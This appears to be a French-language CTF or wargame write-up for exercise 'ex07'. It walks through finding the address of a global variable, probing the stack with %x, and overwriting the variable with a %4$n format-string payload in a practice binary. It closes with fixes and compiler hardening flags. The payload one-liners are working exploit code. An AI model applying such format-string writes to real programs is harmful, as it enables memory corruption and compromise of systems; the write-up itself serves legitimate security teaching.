# ex07 — Exploit de chaîne de format

## 🎯 Objectif
Affichez la ligne de réussite :
```
you have modified the target :)
```
en exploitant une **vulnérabilité de chaîne de format** pour modifier la variable globale `target`.

---

## 🧭 Reconnaissance

1) Trouvez le symbole :
```bash
objdump -t ./bin | grep -i '\btarget\b'
```
Résultat affiché (exemple) :
```
080496e4 g     O .bss  00000004 target
```
Donc **target = `0x080496e4`** (globale inscriptible).

2) Inspectez la vulnérabilité :
```bash
gdb -q ./bin
(gdb) break vuln
(gdb) run
(gdb) disassemble vuln
```
Comportement clé (résumé) :
- Lit l'entrée avec `fgets` dans un tampon de pile.
- **Appelle directement `printf(buf)`** → bug classique de chaîne de format.
- Effectue ensuite une logique basée sur la valeur dans `target`, puis affiche le succès lorsque celle-ci est correcte.

---

## 🔍 Trouvez notre position dans la pile (index) dans `printf`

Nous devons savoir **quel argument positionnel** fait référence à **nos données dans la pile** afin de pouvoir diriger `%n` vers la bonne adresse.

Testez avec le dump `%x` jusqu'à ce que vous voyiez `41414141` (« AAAA ») :
```bash
python -c "print('AAAA ' + ' %08x' * 30)" | ./bin
```
Parmi les résultats, nous avons vu un `41414141`, ce qui nous indique que notre contenu est accessible. Le comptage des positions a montré que notre adresse/charge utile est accessible via la **position 4** → nous utiliserons **`%4$...`** dans la chaîne de format finale.

> Votre écran de sondage a affiché `41414141`, et la charge utile finale a utilisé `%4$n`, confirmant **POS = 4**.

---

## 💥 Exploit

Nous allons **placer l'adresse de la cible** au début de l'entrée, puis utiliser `%4$n` pour **écrire le nombre d'octets imprimés jusqu'à présent** dans cette adresse. Nous complétons avec `“A”` afin que le nombre d'octets corresponde à la valeur souhaitée.

Charge utile fonctionnelle (celle que nous avons utilisée) :

```bash
python -c "print('\xe4\x96\x04\x08' + 'A'*60 + '%4\$n')" | ./bin
```

- `\xe4\x96\x04\x08` = `0x080496e4` en **little endian** (adresse de `target`).
- `“A”*60` complète la longueur imprimée.
- `%4\$n` écrit le nombre actuel d'« octets imprimés » dans le **quatrième** argument printf, que nous avons configuré pour être l'**adresse que nous avons placée**.
- Le programme atteint alors la branche de réussite et affiche :
```
  vous avez modifié la cible :)
  ```

> Remarque : dans ce binaire, l'impression d'environ 64 octets avant `%n` a satisfait la vérification. Nous avons utilisé 60 `“A”` dans la pratique ; combiné aux effets de sortie environnants dans ce chemin de format, cela a donné la valeur requise à `target`.

---

## ✅ Récapitulatif minimal du raisonnement
- Vulnérabilité : `printf(user_buf)` → **chaîne de format** contrôlée par l'attaquant.
- Primitive : `%n` écrit #octets imprimés à une **adresse prise à partir des arguments variadiques**.
- Astuce : placez **l'adresse à laquelle vous souhaitez écrire** au début de votre tampon et référencez-la par **index positionnel** (`%4$n`).
- Remplissez avec des caractères jusqu'à ce que le **nombre imprimé** soit égal à la valeur requise par la vérification du programme.

---

## 🛡️ Corrections / Renforcement
- Utilisez **toujours** un format fixe :  
  `printf(« %s », buf);` ou mieux `fputs(buf, stdout);`
- Préférez **`snprintf`** / les impressions limitées.
- Compilez avec la sécurité des formats et le renforcement :
```bash
  gcc -Wformat -Wformat-security -D_FORTIFY_SOURCE=2 -O2       -fstack-protector-strong -fPIE -pie -Wl,-z,relro,-z,now -o bin fixed.c
  ```
- Envisagez **`-Wl,-z,noexecstack`** et **`-fno-plt`** comme défense supplémentaire en profondeur.

---

## 🧪 Commandes utilisées (copier/coller)
```bash
# find target
objdump -t ./bin | grep -i '\btarget\b'

# disassemble function
gdb -q ./bin <<'GDB'
set disassembly-flavor intel
break vuln
run
disassemble vuln
quit
GDB

# find position of our data in printf
python -c "print('AAAA ' + ' %08x' * 30)" | ./bin

# final exploit
python -c "print('\xe4\x96\x04\x08' + 'A'*60 + '%4\$n')" | ./bin
```

**Statut :** ✅ Message de réussite obtenu via la chaîne de format `%n` écrite dans `target` à `0x080496e4`.

